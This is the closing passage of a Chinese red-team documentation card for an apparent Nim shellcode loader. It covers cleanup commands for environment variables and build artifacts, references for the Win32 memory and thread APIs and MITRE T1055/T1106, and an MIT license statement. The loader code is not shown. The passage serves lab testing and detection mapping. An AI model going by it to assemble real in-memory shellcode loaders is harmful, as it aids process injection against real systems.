- 恢复环境变量：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_LOG_FILE`、`CSKF_SHELLCODE_FILE`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_LOG_FILE CSKF_SHELLCODE_FILE`），复验 `Get-ChildItem Env:CSKF_*` 或 `env | grep '^CSKF_'` 为空。
- 复验与隔离环境恢复：若自备测试桩创建了子进程或残留线程，只终止自己启动的靶场进程（如 `Stop-Process -Id <TARGET_PID>` 前先 `Get-Process -Id <TARGET_PID>` 核对），或回滚一次性测试虚拟机快照；若采集时启用过 ETW 会话或 Sysmon 配置，用测试前备份恢复并停掉自建会话、删除采集到的 `.etl`/`.evtx` 副本；复验 `<OUT_EXE> --selftest --log-stderr` 退出 0 且临时目录无残留。

清理动作按执行环境选取（只针对本次自建临时目录中的产物）：

| 环境 | 动作 | 命令示例 |
| --- | --- | --- |
| PowerShell | 删除编译产物与临时配置、日志 | `Remove-Item -LiteralPath <OUT_EXE>, cskf.json, cskf.jsonl, nimcache -Recurse -Force -ErrorAction SilentlyContinue` |
| Bash（Git Bash / MSYS2） | 删除同源产物 | `rm -rf <OUT_EXE> cskf.json cskf.jsonl nimcache` |
| PowerShell | 清除临时环境变量并复验 | `Remove-Item Env:CSKF_* -ErrorAction SilentlyContinue; Get-ChildItem Env:CSKF_*` |
| Bash | 清除临时环境变量并复验 | `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_LOG_FILE CSKF_SHELLCODE_FILE; env \| grep '^CSKF_'` |

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元、构建/校验与收尾四节）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线；第 8 节 Nim 2.0+ 基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-189 需求行与交付约定）、[控制通道与远程任务代码卡 README](../README.md)（目录与维护约定；本次按限制只写目标卡文件，未改 README 与交接表）。
- [同目录相近参考卡：Caldera HTML 接触点](../caldera/HTML接触点.md)（代码卡分段、配置/日志表与收尾四节的排布参考）、[C2 流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md)（主机与文件层观测层次）、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。

### 官方文档与版本核对（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Nim Install | <https://nim-lang.org/install.html> | Nim 2.4.4、2.2.16（2026-12-14），最低基线 2.0+；`{.strdefine.}`、`staticRead`、`--app:gui`、`-d:strip` 等编译期与后端选项见 Nim 手册 |
| winim（nimble 包） | `nimble install winim`（2024 版；以本地包内 LICENSE 与 `nimble info winim` 为准） | `import winim/lean` 提供 `VirtualAlloc`、`VirtualProtect`、`CreateThread`、`WaitForSingleObject` 及 Win32 常量；许可待以本地包内文件核实 |
| VirtualAlloc function (memoryapi.h) | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc> | `MEM_COMMIT`/`MEM_RESERVE`、`PAGE_READWRITE` 与 `SIZE_T` 参数语义 |
| VirtualProtect function (memoryapi.h) | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> | `PAGE_EXECUTE_READ`、`lpflOldProtect` 与失败返回 0 的语义 |
| CreateThread function (processthreadsapi.h) | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread> | `LPTHREAD_START_ROUTINE` 入口与同进程线程创建语义 |
| WaitForSingleObject function (synchapi.h) | <https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-waitforsingleobject> | `INFINITE`、`WAIT_OBJECT_0`、`WAIT_TIMEOUT`、`WAIT_FAILED` 返回值 |
| Sysmon / PE Format / MITRE ATT&CK | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> ；<https://learn.microsoft.com/en-us/windows/win32/debug/pe-format> ；<https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1106/> | Sysmon 1/8/10 作用域、PE 子系统与导入表字段、T1055/T1106 编号与名称 |

### 许可

本文与所附 Nim 源码为项目原创内容，采用 MIT 许可（项目补写），编写日期 2026-12-23。文中引用的 Nim、winim、Microsoft、MinGW-w64 与 MITRE ATT&CK 名称、API 名、事件编号、技术编号与 URL 归各自发布方所有，仅作出处标注与事实核对；Nim 与 winim 各自遵守其原许可。文中不包含真实 C2 地址、令牌、凭据、密钥与真实恶意载荷，示例时间戳、前 16 字节十六进制前缀与日志字段均为虚构或由运行时派生。

取得日期：2026-12-23。
